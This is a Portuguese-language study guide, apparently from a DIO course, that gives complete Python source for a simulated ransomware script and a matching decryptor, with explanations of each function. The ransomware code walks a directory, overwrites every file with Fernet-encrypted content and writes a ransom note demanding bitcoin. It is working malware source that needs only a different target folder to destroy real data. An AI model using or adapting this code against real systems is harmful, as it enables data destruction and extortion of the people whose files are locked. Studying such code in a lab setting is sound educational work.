# Guia de Estudos: Simulação de Criptografia e Decrypter em Python

Este material reúne os códigos completos de **Criptografia** e **Recuperação (Descriptografia)**, acompanhados da explicação detalhada de cada função, parâmetro e conceito envolvido.

---

## 1. Visão Geral: Como Funciona o Processo

Nesta simulação educacional do curso da DIO, utilizamos:
* **`cryptography.fernet`**: Uma implementação de **criptografia simétrica** (AES no modo CBC com autenticação HMAC-SHA256). Isso significa que **a mesma chave que tranca é a única capaz de destrancar**.
* **`os`**: Módulo padrão do Python para interagir com o sistema operacional, navegar em diretórios e manipular caminhos de arquivos.

---

## 2. Código 1: O Script de Bloqueio (`ransomware.py`)

### Código Completo

```python
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de aviso
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Processo executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
```

### Explicação Detalhada de Cada Função

#### `gerar_chave()`
* **Parâmetros:** Nenhum `()`.
* **O que faz:**
  1. `chave = Fernet.generate_key()`: Gera uma chave forte e aleatória em bytes.
  2. `with open("chave.key", "wb")`: Abre o arquivo no modo `"wb"` (*Write Binary*), obrigatório para dados binários.
  3. `chave_file.write(chave)`: Grava a chave no disco.

#### `carregar_chave()`
* **Parâmetros:** Nenhum `()`.
* **O que faz:** Abre o arquivo `chave.key` no modo `"rb"` (*Read Binary*) e devolve a chave lida.

#### `criptografar_arquivo(arquivo, chave)`
* **Parâmetros:**
  * `arquivo`: Caminho do arquivo a ser modificado (ex: `"test_files/senhas.txt"`).
  * `chave`: A chave gerada pelo Fernet.
* **O que faz:**
  1. `f = Fernet(chave)`: Prepara o motor com a chave.
  2. `dados = file.read()`: Lê o conteúdo original em bytes.
  3. `dados_encriptados = f.encrypt(dados)`: Transforma os dados em texto cifrado ilegível.
  4. `file.write(dados_encriptados)`: Sobrescreve o arquivo com os dados cifrados.

#### `encontrar_arquivos(diretorio)`
* **Parâmetros:**
  * `diretorio`: Pasta alvo a ser varrida (ex: `"test_files"`).
* **O que faz:**
  1. Cria uma lista vazia `lista = []`.
  2. `os.walk(diretorio)`: Varre pastas e subpastas.
  3. `caminho = os.path.join(raiz, nome)`: Monta o caminho completo do arquivo.
  4. Ignora o próprio script e a chave gerada para não corrompê-los.
  5. Retorna a lista de caminhos encontrados.

---

## 3. Código 2: O Script de Recuperação (`descriptografar.py`)

### Código Completo

```python
from cryptography.fernet import Fernet
import os

# 1. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

# 2. Descriptografar um único arquivo
def descriptografar_arquivos(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

# 3. Encontrar arquivos para recuperar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "descriptografar.py" and not nome.endswith(".key") and nome != "LEIA ISSO.txt":
                lista.append(caminho)
    return lista

# 4. Execução principal da recuperação
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivos(arquivo, chave)
    print("Arquivos restaurados com sucesso!")

if __name__ == "__main__":
    main()
```

### Explicação Detalhada da Recuperação

#### `descriptografar_arquivos(arquivo, chave)`
* **Parâmetros:**
  * `arquivo`: Caminho do arquivo cifrado.
  * `chave`: A mesma chave usada para trancar.
* **O que faz:**
  1. Inicializa o Fernet com a chave correta.
  2. Lê os bytes cifrados do arquivo.
  3. `f.decrypt(dados)`: Aplica a transformação inversa restaurando os dados originais.
  4. Sobrescreve o arquivo de volta com o conteúdo legível.

---

## 4. Tabela Resumo: Bloqueio vs Recuperação

| Etapa | No Bloqueio | Na Recuperação |
| :--- | :--- | :--- |
| **Chave** | Cria e salva (`Fernet.generate_key()`) | Apenas lê com `carregar_chave()` |
| **Operação Fernet** | `f.encrypt(dados)` *(tranca)* | `f.decrypt(dados)` *(destranca)* |
| **Conteúdo** | Sobrescreve com dados cifrados | Sobrescreve com dados restaurados |
| **Finalização** | Gera aviso `LEIA ISSO.txt` | Confirma restauração no console |

---

## 5. Dicas Importantes de Python

1. **Modos de Arquivo (`open`):**
   * `"wb"`: Escrita Binária (Write Binary) para dados cifrados e chaves.
   * `"rb"`: Leitura Binária (Read Binary) para ler bytes brutos.
   * `"w"`: Escrita de texto puro comum.
2. **Cláusula `with open(...)`**: Fecha o arquivo automaticamente ao final do bloco, prevenindo travamentos no sistema operacional.
3. **Ponto de entrada:** `if __name__ == "__main__":` garante execução apenas quando o script for chamado diretamente via terminal.
